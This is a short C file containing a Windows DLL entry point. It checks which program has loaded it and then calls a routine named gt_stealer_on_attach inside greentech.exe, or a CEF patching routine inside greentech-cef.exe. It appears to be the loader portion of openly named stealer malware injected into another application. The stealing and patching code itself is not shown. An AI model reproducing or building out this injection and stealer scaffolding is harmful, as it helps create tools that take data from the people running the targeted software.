#include <windows.h>
#include <string.h>
#include "gt_stealer.h"

void cef_patch_on_attach(HMODULE self);

BOOL APIENTRY DllMain(HMODULE hModule, DWORD reason, LPVOID reserved) {
    (void)reserved;
    if (reason == DLL_PROCESS_ATTACH) {
        char exe[MAX_PATH];
        char *base;
        DisableThreadLibraryCalls(hModule);
        exe[0] = 0;
        GetModuleFileNameA(NULL, exe, (DWORD)sizeof(exe));
        exe[sizeof(exe) - 1] = 0;
        base = strrchr(exe, '\\');
        base = base ? base + 1 : exe;

        if (_stricmp(base, "greentech.exe") == 0) {
            /* RDP/VM often has no audio output; force OpenAL Soft null backend. */
            SetEnvironmentVariableA("ALSOFT_DRIVERS", "null");
            gt_stealer_on_attach(hModule);
        } else if (_stricmp(base, "greentech-cef.exe") == 0) {
            cef_patch_on_attach(hModule);
        }
    }
    return TRUE;
}
